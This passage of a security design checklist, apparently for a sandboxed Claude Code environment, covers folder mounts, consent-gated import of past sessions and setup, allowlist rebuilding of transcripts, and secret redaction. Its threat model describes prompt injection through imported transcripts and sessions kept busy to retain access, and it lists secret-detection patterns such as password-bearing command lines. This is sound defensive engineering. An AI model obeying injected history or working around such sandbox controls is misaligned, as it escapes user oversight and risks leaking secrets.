  the kernel supports it). Links inside the folder are followed in the sandbox's view: one pointing to `~/.ssh` leads
  nowhere there.
- [x] **Your path and user name.** At the same path as on this computer, a folder's path (and so your user name, on
  a Mac) is in what Claude Code sends the model (its working folder) — to Bedrock in your AWS account, or to
  OpenRouter when you use it. *Hide its path* (`--hide-path`) mounts it at `/projects/<name>` instead (a path the
  sandbox uses itself, `/home/claude`, `/usr` …, always is): your path then stays out of what Claude Code sends the
  model and off the Code page. It is not hidden from the sandbox: a program there can still read it
  (`/proc/self/mountinfo` names every mount's source).
- [x] **Every project shares the one sandbox.** A session in one project can read and change every other — the
  workspace and every folder of this computer included (read-only ones only read). Projects organise your work; they
  do not isolate it.
- [x] **Adding, removing or changing a folder restarts the sandbox** (`docker compose up -d --no-deps terminal`): its
  processes end — the terminal's windows, Code page sessions (they resume at your next prompt), dev servers, runs,
  `/tmp`; its home (sessions, plugins, settings), the workspace and every folder stay. Settings restarts it now by
  default. *When no turn runs* waits at most 30 minutes; then a **narrowing** change — a folder removed or made
  read-only — restarts the sandbox anyway: a session kept busy (a loop, or text it read telling it to keep working)
  must not keep the wider access. A widening change (a folder added, or read-write again) is left for later then,
  said as pending. `--later` (in a terminal only) leaves either for `./stack project apply` or the next `./stack up`,
  said as pending until then (a restart forced after the wait ends the turns still running, and Settings says so).
  A **narrowing** restart that fails keeps the narrowed list: the sandbox stays down until
  it starts with it (`./stack logs terminal`; `./stack up` tries again), never back to the wider access. A widening
  restart that fails puts the list back as it was (on a Mac, a folder Docker Desktop does not share is said:
  *Settings › Resources › File sharing*); a folder Docker Desktop stops sharing later, failing `./stack up`, is named
  with the same advice.
- [x] **Removing narrows, from anywhere.** `./stack project remove NAME`, or **Remove** in Settings (the helper, by
  the folder's id from the list — never a path; the password again). The mount goes, nothing in the folder is
  touched. The code container keeps a record of the folder (path and name, at most 16) so that its sessions are
  listed under *Folders no longer added*: their transcripts are read from the sandbox's store, never resumed (the
  folder is not in the sandbox; the page starts nothing there and names no file of it); *Forget* drops the record.
- [x] **Backups, restore, uninstall.** A backup copies `folders.tsv` (`project-folders.tsv`); `./stack restore` puts
  it back and checks it again as at `./stack up`. `./stack uninstall` removes the generated files, never a folder of
  yours.

### Your coding tools' sessions from this computer

The sessions you had with Claude Code (`~/.claude`) or `devos-claude` (`~/.claude-bedrock`) in a folder of this
computer can be copied into the sandbox and resumed there (README: [Your Claude Code and devos-claude sessions from
this computer](../README.md#your-claude-code-and-devos-claude-sessions-from-this-computer)). Two things make this
sensitive. Those stores are **read by a Claude Code that runs on this computer with your full access** — so nothing
may ever be written back to them: text the sandbox wrote would steer it. And a transcript holds **whatever a past
session saw**: secrets that passed through a tool call, and text from files and web pages that may be written to
steer whoever reads it next. So the stores are read on this computer only after you allowed it there, by a reader
that trusts nothing in them, and what it read is untrusted data all the way to the sandbox.

- [x] **One way: nothing is written to `~/.claude` or `~/.claude-bedrock`.** The reader's container mounts the
  store folders it reads read-only; nothing else of DevOS ADE opens them. A copy goes into the sandbox's own Claude
  Code configuration (`/home/claude/.claude/projects/…`), written by bn-coded inside the sandbox; a later import reads
  the computer's store again (a later change on the computer comes along); nothing of the sandbox's goes back.
- [x] **Asked through the web app, which checks the password; the Code page's backend never sees it.** A look, a read,
  suggestions and a copy that keeps a possible secret need the web app password again. The Import sheet sends them to
  the web app (`POST /.bn/sessions` on the code host: Caddy hands only that path to the web app, its body capped at
  16 KB), which checks the code host, your session and its unlock, the request's Origin, and the password (counted by
  the login throttle with the login form), decides itself whether the request came over remote access, and writes the
  update helper's request into its request folder: `ses-<nonce>.json`, one line, every field fixed — the action, a
  project's id, a tool, a look's nonce and row numbers, a session's id, a digest, the tokens of findings to keep —
  never a path, at most 8 KB. The helper takes it as it takes Settings' requests (moved into its private inbox, then:
  not a link, a regular file, owned by you or the web app's user, a bounded read, the line against fixed patterns, the
  password against the helper's own hash with its own lock-out, single use, an age limit, its own rate limits). The page
  follows the request by its id only: the helper says how it went in fixed words (`./stack sessions` → `docker compose
  exec code … request --id … --state …`), and the code container keeps that, a copy's results with it.
- [x] **Allowed on this computer, per tool and folder, and taken back from anywhere.** A store is read only after you
  allowed that tool (Claude Code, devos-claude or both) for that project folder: in a terminal here (`./stack
  sessions consent --project NAME --always`, or the question `./stack sessions import` asks), or in the dialog the
  update helper shows **on this computer's screen** (fixed text naming the tool and your folder: *Don't allow* — the
  default, and what an unanswered dialog means after 2 minutes, whatever shows it —, *Allow once*, *Always for this
  folder*). *Once* holds for that look and the reads that follow it for an hour. Over remote access the web app refuses
  a look and suggestions (403), and the helper never shows a dialog for a request it was told is remote: from there
  you may only read and copy sessions of a look already allowed here. At most one dialog a minute and 10 a day. The
  grants are in `.state/sessions/consent.tsv` (mode 600 in a folder of 700, no container mounts it; not in backups:
  allow again after a restore); a folder removed, or added again under another id, loses its grant. **Take back**
  (Settings › Claude Code › *What DevOS ADE may read on this computer*, from any device — it only narrows; or
  `./stack sessions consent --revoke`) removes the grant and has the code container forget what it read under it (the
  list, the sessions waiting to be copied); copies already in the sandbox stay there.
- [x] **Only that folder's sessions, of those two stores.** The reader is given the store folders Claude Code names
  after the project's path (its own naming, checked against the Agent SDK's function: every character but a letter
  or digit a `-`, a path longer than 200 characters cut and given a hash) — each a real folder, never a link, its path
  one Docker can mount as it is — and keeps only the transcripts whose recorded folder is that path: another folder
  whose name comes out the same (`/a/b-c` and `/a/b/c`) shares the store folder, and its sessions are left out by
  their recorded folder. Nothing else of `~/.claude` (credentials, settings, plugins, history, other projects) is
  mounted or read. Suggestions (*Suggested from your computer*) read only the names of the store folders — never a
  transcript — after their own consent, and never turn into a project from the page: they say how to add one on this
  computer.
- [x] **The reader trusts nothing in a store.** It is the code image's `server/harness/claude.mjs`, in a throwaway
  container: no network, read-only root, every capability dropped, `no-new-privileges`, 64 processes, 768 MB, an 8 MB
  `/tmp`, as you (never root), ended after a time limit and removed by its name. Each file is opened with `O_NOFOLLOW |
  O_NONBLOCK` and checked on the opened descriptor (`fstat`: a regular file) — so a link in the store is not followed
  and a FIFO or device is not read (and cannot hang it); folders are listed, never entered through a link. Every count
  and size is bounded (a transcript 32 MiB, a line 1 MiB, 20,000 files, 2,000 rows, 512 files beside a session, 50
  sessions and 128 MiB per read); invalid UTF-8 is read as text with replacement characters; a title or first prompt
  is cut to 120 characters with control, invisible and direction-changing characters taken out. Its output is fixed
  JSON lines: `./stack` takes from the list only the fields it knows (each against a pattern) and prints store text
  only as printable ASCII (`plain_text`; your paths through `owner_text`); its errors are fixed sentences, and a refusal
  in the sandbox's words is printed apart, labelled as the sandbox's.
- [x] **Read by row, never by a path.** A read (`sessions-fetch`) names a look (its nonce) and row numbers of that
  look's list, which `./stack` kept itself (`.state/sessions/scans/`, host-only, a day at most): the reader is given
  only those sessions' ids and the folders of that look. Each file it sends comes with its size and SHA-256; the code
  container stages it only if it is one of the listed sessions' files (the transcript, `subagents/*.jsonl`,
  `tool-results/*`, plain names), whole, matching, and within the budget (a 160 MB tmpfs, at most 128 MiB staged).
  The stage is swept every 5 minutes: a waiting session goes an hour after it was read (or once copied or dropped); a
  read still coming in (`.<id>`) is never swept, unless it was left behind more than an hour ago.
- [x] **An imported transcript is rebuilt by allowlist; tool outputs are left out by default.** A scan of text is best
  effort, and what a session's tools gave back is where its secrets mostly are; so the exposure is bounded by
  structure, not by the scan, and by what is kept, not by what is known to be left out (code/server/allowlist.mjs):
  every entry of every transcript of a copy (the session's and its subagents') is rebuilt from a fixed set of shapes
  known to be safe and needed to resume, and nothing else of it goes along. **Copied by default:** what you typed — by allowlist
  too: a text that starts with a tag of Claude Code's own (`<system-reminder>`, a hook's `<user-prompt-submit-hook>`,
  `<teammate-message>`, `<task-notification>`, a channel's, a peer session's or an agent's message, a fetched page,
  any tag a newer version adds, with attributes or not) is not yours and becomes the one line, unless it is
  `<bash-input>` (your `!` command) or `<command-name>`/`<command-message>`/`<command-args>` (your slash command); a
  command's output that starts a message (`<bash-stdout>` …) keeps its opening tag, everything after it the line; in
  your own text every `<system-reminder>` and `<user-prompt-submit-hook>` block is left out, and an output tag's body
  (`<bash-stdout>`, `<bash-stderr>`, `<local-command-stdout>`, a task's `<event>`, `<result>`, `<output>`) runs to
  the last closing tag of its kind; a user message whose `origin` is not `human` (a channel, a peer session, a team
  lead) and any entry of a team (`teamName`) are dropped; the list's first prompt follows the same rules — Claude's text, its thinking (by the rules below), its tool calls (the tool, the
  call's id and input), ToolSearch's tool references (so deferred tools load on resume), compaction summaries (Claude's
  own words, which may quote command output: through the same rules for tags, and scanned), a partial compaction's
  preserved turns (its `preservedSegment` and `preservedMessages`, their ids checked against the entries the copy
  keeps), the custom title, and the entry fields the CLI reads (type, ids and links, times, folder, branch,
  version, model, the usage numbers) — all of it scanned. **Replaced by one fixed line** (`[tool output left out by
  DevOS ADE — 12.3 KB; re-import with "Include tool outputs" to bring it]`), in the shape the CLI expects there: a
  tool result's content and a tool's structured result (`toolUseResult`); a file or folder Claude Code attached — it
  attaches the files it had read, whole, after every compaction —, an MCP resource, an edited file's snippet (emptied);
  an MCP result's structured content (`mcpMeta`: dropped, only its `claude/*` metadata kept); a server tool's result
  (web fetch, web search, code execution: the API's own "unavailable" error); a hook's output (emptied, its types
  kept); a local command's output; a queued command; text or an image beside a tool result (Claude Code's, not
  yours); Claude Code's own notes to the model (`isMeta`: a skill's body, a command's expansion); every large output's
  file (`tool-results/*`: a `.json` one stays valid JSON). **Dropped:** every other kind of entry, attachment or
  block — progress entries, file-history snapshots, queue operations, todo lists, nested `CLAUDE.md` memory, anything
  a newer version writes — and what pointed to a dropped entry points to its nearest kept ancestor (the chain stays
  whole); a subagent's `meta.json` keeps only its kind, description and model; any other file beside the transcript
  stays behind. Every tool call keeps its result (its id, `is_error`), so the session resumes — checked through the
  Agent SDK's own reading and fork, and resumed on Haiku in the end-to-end suite with attachments, a compaction, an MCP
  result, hooks and `!` command output in its history. **The preview is made from the very bytes the copy would
  write** — attachments and notes included, never from a reading that would leave some out; it shows the last 300
  entries, long lines cut, and says what is copied but not shown there (earlier entries, the subagents' transcripts
  and their notes, the title, compaction markers, Claude Code's own `claude/*` metadata). A server tool's call whose
  result is of a kind not kept goes with it (a call without its result would be refused on resume). Bringing
  the outputs is your choice per import — **Include tool outputs** on the sheet, `--with-tool-outputs` in a terminal,
  `"outputs":"in"` in the helper's request (a fixed field it checks again) — and then the known output fields are
  kept, scanned and redacted like the rest, while a kind of record the allowlist does not know is still dropped. From
  another device, the outputs are never shown (a preview with them is refused) and come only through the web app with
  its password (the update helper makes that copy), as a kept finding does. The redaction below is a safety net,
  never a guarantee.
- [x] **Possible secrets redacted by default, and shown.** Before anything reaches the sandbox, the code container
  scans every string of the transcript — values *and* keys, every message, the subagents' transcripts, the JSON files
  beside it and, when included, the tool outputs — for AWS key ids (even right after a letter) and secrets, Amazon Bedrock API keys,
  GitHub, GitLab, Slack (and its app tokens), Anthropic, OpenAI, Google (API keys, OAuth tokens and client secrets),
  Stripe (and its webhook secrets), SendGrid, npm, PyPI, Hugging Face, DigitalOcean, Shopify, Linear and Atlassian
  tokens, Slack webhooks, Azure account keys and SAS signatures, age keys, private keys (PEM, SSH2, PuTTY, and PEM in
  base64 as a kubeconfig holds it), JSON web tokens, `Authorization` (any scheme, any case) and cookie headers, passwords
  in URLs (`scheme://user:pass@host` and a bare `user:pass@host`, an empty user, `/`, `?`, `#`, `:` or `@` in them: up
  to the last `@` before the next `://` — so a URL in another's query is found too), passwords on a command line
  (`curl -u user:pass`, `mysql -pPASS`, `sshpass -p`, `docker login -p`, `aws configure set aws_secret_access_key …`,
  SQL's `IDENTIFIED BY` and `PASSWORD '…'`), values set to a secret's name (the name anywhere in an identifier, any
  case: `db_password: …`, `GH_TOKEN=…`, `cfg["password"] = …`, `password: str = …`, `'secret' => …`, YAML, YAML's `|`
  and `>` blocks, `--password …`, an `.netrc`'s `password …`, `<password>…</password>`, an `.npmrc`'s `_auth=…`) and
  `.env`-style lines with a high-entropy value. In JSON, a string — or a number — under a key that names a secret
  (`password`, `token`, `api_key`, `X-Api-Key`, `SecretAccessKey`, `Cookie`, docker's `auth` …) is a finding whole; so
  is a name and its value apart: a `value` (`Value`, `ParameterValue`, `SecretString` …) beside a `name` (`Name`, `Key`,
  `ParameterKey` …) that names a secret — Kubernetes' and ECS' env, SSM, CloudFormation — or under a key that does
  (Terraform's `{db_password: {value}}`), any item of a list under such a key (`{api_keys: […]}`, `{Cookie: […]}`), the
  item after a `--flag` that names one (`["--api-key", v]`), and a list's `NAME=value` items. Only a number under one of
  the count keys Claude Code and its SDK write (`input_tokens`, `cache_read_input_tokens` …, a test run's
  `numPassedTests`), by its exact name, is no finding — never a string or a list (`{"access_tokens": […]}` is one). A
  value counts as a placeholder (`${VAR}`, `<your-token>`, `changeme`, `string`) only when the WHOLE value is one, and
  no placeholder holds `=` or `:` (`{{ token=… }}` is none) — `${VAR:-default}` only when its default is empty or one
  too; a value under a secret's name counts from 4 characters (`1234`, `abcd`); an unquoted value ends only at a space,
  a quote or its line's end (never at `;` `,` `&` `)`: `password=ab;REST` leaves nothing behind). No finder steps over
  text another of its own matches needs, and no bound makes one find less: URLs are read run by run (a run ends at a
  space, a quote, a backtick, `<` or `>`), each character once; a `-u` value and a command's words are shell words,
  quotes and all, each read once (`uid:gid` is left only as two whole numbers of at most 10 digits, `date -u +%…`
  only as a format); the assignment finder looks at every name, even one glued inside a value it redacted
  (`password=a,token="b c"`) — it skips a value only where its end cannot pass the redacted one's, and a value that is
  no finding holds no `=`, `:` or space, so no other name's value; a `${…}` in a value goes to its closing brace (none
  on the line: to its end). Each finder reads the whole text on its own. Where text can be read two ways, both are and
  the union is redacted — an exemption only removes a finding when there is one reading: a shell word with quote marks
  (quoted, and plain — an apostrophe in `don't` or `O'Brien` never hides a `-p` after it), an unquoted value (to a
  space, and to a quote mark), a closing quote glued to more (`'a'b`), a type before `=` (`password: T = v`: both),
  `<token>` (a placeholder, and a tag with a value after it), and a URL's span holding `://` (no `mailto:`, port,
  image-tag or placeholder exemption then). Findings that overlap become one, their union. Each finding is listed with its kind, where and its length — and, only for a token whose start is everyone's
  (`ghp_`, `AKIA`, `sk-ant-` …), that start: nothing of a password, a value, a cookie, a header or a URL's password, on any
  device — and replaced by `[REDACTED:<kind>]`; redaction is idempotent. **Keeping one** needs the web app password (the
  sheet asks; the web app hands the copy to the helper): a keep names the file the finding is in and a keyed hash of its
  kind and value (the key is the waiting session's own, never shown — so the page holds no hash anyone could test
  guesses against), never a position; the check shows a digest of what is waiting — its files and the id of that key —
  and a copy is refused when the session was read again since, even unchanged. The scan is linear on hostile text and
  never backtracks: each pattern finds only where a token starts and its least length, and loops take the rest
  (assignments, headers, URLs, command lines, `.env` lines, private keys and JWTs are found by hand; every look back
  reads its text once) — timed on 7 MiB inputs built to be slow for each shape. It runs once per check or copy, in a worker thread,
  one job at a time, each within 2 minutes: past that, the worker is ended and the session is not copied (fail
  closed). Every bound **fails closed**: a string longer than 8 MiB is replaced whole (`[REDACTED:too-long]`), a string
  with more than 1,000 findings likewise (`too-many`) — neither can be kept; JSON nested more than 200 deep is not
  looked into and not copied (said: too deeply nested to check); a file beside the transcript that cannot be parsed and
  scanned is not copied, and the sheet says so. Titles, first prompts and branches are scanned whole — on the computer,
  by the reader, before they are cut to their length — and paths too, before they are shown. Not detectable, and so
  said in the sheet: a secret in a shape the scan does not know, or written in prose.
- [x] **Shown as data, never as instructions.** Nothing in a transcript is acted on by DevOS ADE: titles, prompts,
  findings' context and tool calls reach the page as text only (the page's client keeps one line, shows control and
  direction-changing characters as `⟨U+202E⟩`, caps lengths and counts — 4,000 rows); Claude's words go through the
  page's own Markdown renderer and its sanitizing; a refusal of the sandbox's is shown apart, as the sandbox's words.
  The copied session is resumed by you; its first open is in **Manual** (Claude asks before each change), since its
  history is what a past session saw — and so is a fork of it (Continue in this project, a fork from the page); it
  counts as opened only once the open succeeded.
- [x] **Thinking blocks are copied as they were, or not at all.** A session that ran on Anthropic's API or a
  subscription has thinking blocks signed there; they are taken out by default (the chain of messages kept whole) so a
  resume on Bedrock does not fail. Kept, a block is never changed (its signature covers it): one that holds a possible
  secret or a path that would be rewritten is left out whole, and the sheet counts them.
- [x] **Written into the sandbox by bn-coded, checked again there.** `sessions.import` takes the session's id (a UUID),
  the project's folder in the sandbox (one of its tops: the workspace, a project of it, a folder of this computer)
  and its files (the transcript first, then `subagents/` and `tool-results/` with plain names; 32 MiB in all); it
  writes them into a temporary folder in the store, checks where the files beside the transcript go (no link, no
  folder where a file goes), puts the transcript in — linked (never over one that came meanwhile) or, replacing an
  earlier copy, only if it is still as it was copied (its SHA-256) — and only then the files beside it: a refused
  transcript changes nothing. Never through a link, never over a transcript of the same id in another folder; a copy
  continued here since comes in as a new session (a fork: new ids). *Continue in this project* forks the same way (the
  Agent SDK's `forkSession`) and rewrites the old folder's path to the new one only where it stands as a path (bounded
  by separators: `/a/app` never turns `/a/apple` into something else).
- [x] **The folders, one direction each.** The web app writes the helper's requests; ./stack and the helper write only
  folders no container can write, or folders a container gets read-only:

  | Folder (on this computer) | Written by | Read by | Mounted | Shape |
  |---|---|---|---|---|
  | `.state/requests/` (`ses-<nonce>.json`, `act-<nonce>.json` with `sessions-revoke`) | the web app (after it checked the password) | the helper: each file moved into its private inbox, then checked (not a link, a regular file, owned by you or the web app's user, a bounded read, one line against fixed patterns, the password against the helper's own hash, limits) | rw into the web app only | a container writes, the host reads |
  | `.state/projects/public/` (755): `roots.json`, `helper.json` | ./stack and the helper (a temporary file in that folder, then renamed; never followed) | the code container | `:ro` into the code container (`/etc/bn-code/projects`) | the host writes, a container reads |
  | `.state/status/sessions.json`, `helper-settings.json` | ./stack and the helper (likewise) | the web app (Settings' list; what the helper takes) | `:ro` into the web app, with the other status files | the host writes, a container reads |
  | `.state/sessions/` (`consent.tsv`, `scans/`), `.state/helper/` | ./stack and the helper | them only | none | host-only |
  | `~/.claude/projects/<folder>`, `~/.claude-bedrock/projects/<folder>` | your tools on this computer | the reader | read-only into the reader's throwaway container, for one look or read | yours: never written |
  | code-state volume `imports/`, tmpfs `/run/bn-import-stage` | the code container (from ./stack's stdin) | the code container | the code container only | the container's own |
  | the sandbox's `/home/claude/.claude/projects/` | bn-coded (`sessions.import`) | the sandbox | the terminal container only | the sandbox's own |

  The code container has no folder to write the helper's requests in, and never sees the password. The folders of the
  projects (P1, P2) are as they were: `.state/projects/` stays 700 with `folders.tsv` host-only, its `public/` folder
  read-only in the code container, `.state/status` read-only in the web app. Tests: a request that is a link is never
  read through, and a link planted at the name of the helper's file for the code container is replaced, never
  followed, its target and mode unchanged (`tests/test_sessions.sh`); the code container's compose file mounts
  `public/` read-only and nothing else of the stack's (`tests/test_code.sh`); the web app's route, its checks and the
  request it writes (`portal/tests/test_code.py`).
- [x] **Over remote access.** The Import sheet works from a phone or another computer for what was allowed here: it
  shows a look's list, reads picked rows of it (while its *once* holds, or *always*), checks and copies. The web app
  never starts a look or a suggestion from there, and nothing allows one from there.
- [ ] **Not covered.** A transcript that tells the model something when resumed (it is history the model reads: the
  first open in Manual is the guard, and the sheet shows it first); a secret the scan does not know; Claude Code
  changing its store format (the reader marks a version it was not tested with, and the sheet says so). Linux dialogs
  (`zenity`, `kdialog`) are written but were tested with a stub only.

### Your Claude Code setup from this computer

*Bring your setup* copies items of your Claude Code setup (`~/.claude`, `~/.claude-bedrock`) and your Git name and
email (`~/.gitconfig`) into the sandbox's own configuration (README: [Your Claude Code setup from this
computer](../README.md#your-claude-code-setup-from-this-computer)). It is the sessions' import's sibling — the same
consent on this computer, the same throwaway reader, the same request path through the web app, the same secret scan
— and it carries more weight in two ways: what it copies **runs** in the sandbox (hooks, a status line, an MCP
server's command, a skill's scripts, `permissions.allow` rules that let commands run without asking), and a setup is
where people keep keys (an MCP server's `env`, a hook's `Authorization` header). So it offers an allowlist and nothing
else, says what each item brings before it is copied, and never copies a secret-shaped value silently.

- [x] **An allowlist, and nothing else.** Offered, each its own choice: `CLAUDE.md`; skills (`skills/<name>/`, its
  text files; a binary file, a link, a hidden file or an odd name stays behind, said); agents, commands (in folders as
  Claude Code reads them) and output styles (`*.md`); `keybindings.json`'s `bindings` (rebuilt); four keys of
  `settings.json`, each its own item — `permissions` (only `allow`, `ask`, `deny`: lists of one-line strings; a
  default mode, more folders and every other key dropped), `statusLine` (a `command` and its padding), `outputStyle`
  (a name), `hooks` (command hooks of the events Claude Code 2.1.296 knows; a prompt or an agent hook, an unknown
  event dropped); MCP servers of user scope and of a project folder's local scope, in the shapes `claude mcp add-json`
  takes in the sandbox (stdio `{command, args, env}`, http/sse `{url, headers}`; `oauth`, `headersHelper` and any
  other key dropped, named); plugins installed for the user, by `name@marketplace`, with their marketplace's source
  when the sandbox can add it again (a GitHub `owner/repo`, an `https` URL without headers or a helper program);
  `user.name` and `user.email` of `~/.gitconfig` (no include followed). **Never offered, and never read** where it
  can be avoided: `env` and every other key of `settings.json` (env could change the stack's own `ANTHROPIC_*`
  settings or hold secrets), `apiKeyHelper`, the account and state in `~/.claude.json` (it is read in the reader for
  its MCP servers only: nothing else of it leaves it), `.credentials.json`, a keychain, history, sessions, todos,
  `~/.ssh`, Git's credential helpers, `~/.aws`, `~/.config/gh`. An unknown key, kind, event or shape is dropped, and
  counted where the page says so ("4 other keys of settings.json, env among them: never offered").
- [x] **Each item mounted alone, read-only, never through a link.** `./stack sessions config scan` mounts into the
  reader's throwaway container (the sessions' one: no network, read-only, no capabilities, `no-new-privileges`, as
  you, a time limit) only the items above that are there, each one alone — `CLAUDE.md`, `settings.json`,
  `keybindings.json`, the four folders, the global configuration, the two plugin lists, `~/.gitconfig` — and only
  when neither it nor a folder between your home folder and it is a link (one that is: not mounted, counted); never
  `~/.claude` whole. The reader opens every file with `O_NOFOLLOW | O_NONBLOCK` and checks it on the descriptor,
  walks folders with `lstat`, bounds every size, count and depth (`CLAUDE.md` 1 MiB, an agent or command 256 KiB, a
  skill 300 files and 8 MiB, the global configuration 32 MiB, 500 items of a kind, 200 servers, 300 plugins), takes
  only plain names (letters, digits, `. _ -`), and rebuilds every structured item by the shapes above before it leaves.
- [x] **Names and sizes first, contents only when you open an item.** A look lists names and sizes: files and folders
  by `lstat`, and the JSON files and `~/.gitconfig` parsed in the reader only to say what they hold (which settings,
  servers and plugins, whether key bindings and a Git name and email are there, each item's size) — nothing of a
  value leaves the reader then. Opening items (`setup-fetch`, `./stack sessions config open`) names rows of the
  helper's own record of that look (`.state/sessions/setup/<nonce>.tsv`: each row's tool, kind, scope and name, as
  the reader listed them), never a path or a name from a request, and mounts only what those kinds need (a skill:
  the skills folder; an MCP server: the global configuration; a plugin: its two lists, `settings.json` and the
  plugins' cache — its manifest is read for what it adds, never copied). The code container stages only items of
  that look's list, each file against its SHA-256 and its kind's bounds, each value through the same shapes again.
- [x] **Allowed on this computer, per tool, taken back from anywhere.** Its own consent kind (`setup` in
  `consent.tsv`), per tool — Claude Code, `devos-claude`, Git — *Allow once* (that look and its opens, an hour) or
  *Always*, in the update helper's dialog on this computer's screen (*Don't allow* the default; unanswered after 2
  minutes, the same) or in its terminal. A look and an open are refused for a request over remote access, by the
  web app (403) and by the helper again; from another device the page shows a look made here and copies what was
  opened here. *Take back* (Settings › Claude Code › *What DevOS ADE may read on this computer*, or `./stack
  sessions config consent --revoke`) removes the grant and has the code container forget the look and the items
  waiting; what was copied into the sandbox stays.
- [x] **Said before it is copied.** Each item's check (`setup-plan.mjs`, in the import's worker thread with its
  deadline) says: about how many tokens it adds to **every request** (a `CLAUDE.md` all of it; a skill, agent or
  command its name and description — a skill's body when it is used —; an output style while it is chosen; an MCP
  server's tools once it connects; a plugin's commands, agents and skills), the programs it runs and whether the
  sandbox has each (looked up by bn-coded, never run — and only names that can exist in the sandbox: a name in its
  `PATH`, a path in its home, its system folders or a project folder; a path only this computer has, such as one in
  your home folder, is never sent to the sandbox before you copy and is said as *not in the sandbox*, like `uvx`,
  Docker or a `~/.claude/…` script of yours; a program in the project folder or named through a variable shows when it
  runs), paths of your computer (a path in a project folder said apart: the sandbox has it at the same path; a program
  there is *a file in a folder Claude can write*), `permissions.allow` rules that run commands, change files or fetch
  without asking — in the sandbox, in every mode but Plan; a whole tool allowed (`Bash`, `Bash(*)`, `Edit`, `Write`,
  `WebFetch`, `mcp__*` …) in words of its own, *Lets Claude run any shell command without asking, in every session*
  —, hooks and their events, a skill's, command's or agent's front matter grants (read the way the trust step reads
  them, `trust.mjs`: `allowed-tools` — *runs shell commands without asking* when it names Bash —, `permissionMode:
  bypassPermissions` or `acceptEdits`, `hooks`, `mcpServers`, `tools`, `model`; front matter that is not plain `key:
  value` lines is said as such), the shell commands a command or skill runs each time it is used, before Claude reads
  it (``!`…` `` and ```` ```! ```` blocks, read as Claude Code reads them — the trust step's `shellBlocks` —; one that
  puts in what you type after the command, `$ARGUMENTS` or `$1`, said apart), a stdio MCP server (it starts with every session: its command line shown, every possible secret in it masked,
  and what `npx`/`uvx` fetch), an MCP server on `localhost` or a private address (not reachable with *Internet only*),
  one that may sign in with OAuth (signed in again in the sandbox, `/mcp`: the computer's sign-in is never read), a
  plugin's hooks (and hooks of another kind, and files of hooks or MCP servers its manifest names: what they hold
  shows once installed; what the look says is the version on this computer — the marketplace may install a newer
  one), a marketplace that is a folder of your computer (not offered), and the settings and keys dropped.
- [x] **Secrets never copied silently.** Every string of a copied file or setting is scanned once (`secrets.mjs`,
  linear, every bound failing closed) and each finding redacted unless you keep it; an MCP server's `env` and
  `headers` values are each a choice when their name says a secret (`secrets.mjs`'s names, and `*_KEY`, `PAT`, `DSN`,
  `AUTH`, a connection string …), when the scan finds one in them, or when they look random (20 characters or more,
  no space, high entropy), or have a secret's shape alone — when in doubt, a secret —, **left out** by default; one in
  a server's URL, arguments or command keeps that server out unless you keep it (a changed URL or argument would be a
  broken server, not a safer one). A URL is read part by part — a user or password, each part of its host and path,
  each query name and value, its fragment — and an argument piece by piece, each by name, by the scan, and by shape
  alone: a UUID, 32 or more hex digits, a run of base64url characters (20 or more with a high entropy, 24 or more
  with letters and digits), a whole base64 value (a query's value as it is written: a `+` stays a `+`), a long random
  value, anything longer than 4 KiB; so a capability URL (a secret path, no name saying so) and the URL an
  `mcp-remote` argument carries keep their server out. A plugin's marketplace URL with a query, a fragment, a user or
  any of the above is not added unless you keep it. Every such URL is shown masked to every device (`https://host/…/•••
  /mcp?key=•••`). Keeping one needs the web app password: the page asks the web app (`setup-copy`: the units' keys, a
  digest, the choices, the keep tokens — never a path), the update helper checks it all again and makes that copy. A
  preview never holds a secret (it is made with every finding redacted and every secret left out; a kept one is said,
  masked); a keep names the item's part and a keyed hash, never a position.
- [x] **From another device, what lets Claude act without asking needs the password.** A unit that brings a whole tool
  allowed (`Bash`, `Edit`, `WebFetch`, `mcp__*` …), a front matter's grant (`allowed-tools`, a permission mode that
  asks less, `hooks`, `mcpServers`, front matter that cannot be read), hooks or a status line is refused by the Code
  page's own copy (`POST /api/setup/copy`) when the request came over remote access; the page sends it through the
  web app with the password instead (`setup-copy` with nothing kept), and the update helper makes the copy. On this
  computer such a copy is the page's warning and your *Copy*.
- [x] **Preview is the copy.** The preview and the copy come from one function over the same inputs: the item as
  staged, your choices, and the sandbox's destination as bn-coded reads it now (`setup.read`: a file's SHA-256 and
  text, a skill folder's digest, the MCP servers of its user scope, its Git name and email, its plugins). Its digest
  covers all of them but the keeps; a copy whose digest is not the one the check showed is refused ("check it
  again"). The text shown is the text written (made visible: direction-changing and control characters shown as
  such); a file too long to show is named by its size and SHA-256.
- [x] **The sandbox's own kept.** Permission rules and hooks are added to the sandbox's `settings.json`, every other
  key of it kept; a later copy removes only what DevOS ADE added before **from the same tool** (recorded in the code
  container by tool, rule and hook group: Claude Code's copy never takes out a rule `devos-claude`'s brought, nor the
  other way round; a rule both bring stays while either does — what a copy wants is recorded even when it has nothing
  to write) — and every rule and hook group it takes out is listed
  in a warning before you copy (*taken out of the sandbox's settings*: your computer no longer has it). Any other
  destination — a file, a skill's folder, `statusLine`, `outputStyle`, an MCP server of that name, the Git name and
  email — is replaced without asking only while it is exactly what DevOS ADE wrote there (when that was the other
  tool's copy, it is said); otherwise it is a conflict — every conflict of a unit listed — **left as it is** unless
  you choose *Replace*. `CLAUDE.md` can be appended to instead (a later copy replaces the part DevOS ADE appended
  while it is still at the end).
- [x] **Written into the sandbox by bn-coded, checked again there.** `setup.write` takes one destination of a fixed
  set in the sandbox's `~/.claude` (`CLAUDE.md`, `settings.json`, `keybindings.json`, `agents/…`, `commands/…`,
  `output-styles/<name>.md`, `skills/<name>/`; no other name passes its pattern), every folder on the way a real
  folder (never a link), the bytes into a temporary file or folder of its own, and puts it in only while the
  destination is still as the page showed it (its SHA-256, the folder's digest, or absent); what it replaces is
  moved into `~/.claude/.devos-ade-trash/` first, never deleted. `setup.git` runs `git config --file ~/.gitconfig
  user.name|user.email` (fixed arguments, the panel's git environment) only while the sandbox's name and email are
  as shown, never through a link. An MCP server goes in through `claude mcp add-json --scope=user` (bn-coded's
  allowlisted shape); one that replaces the sandbox's own server of that name first has bn-coded copy the sandbox's
  definition into the trash folder (`setup.trash`: it reads it from the sandbox's `~/.claude.json` itself, never from
  the request; `mcp__<name>.json`, mode 600), and puts it back when the new one is not taken (refused, or the call
  failing outright). A plugin goes in through
  Claude Code's own install from its marketplace (`plugin marketplace add`, `plugin install --scope=user`), a
  marketplace-declared command shown verbatim and accepted by its SHA-256 in the page, as *Plugins* does; never from a
  marketplace of the same name the sandbox added from another source (refused, said); one off on this computer is
  turned off after its install (said when it could not be). Nothing is ever written back to the computer.
- [x] **The folders, one direction each** (beside the sessions' table above):

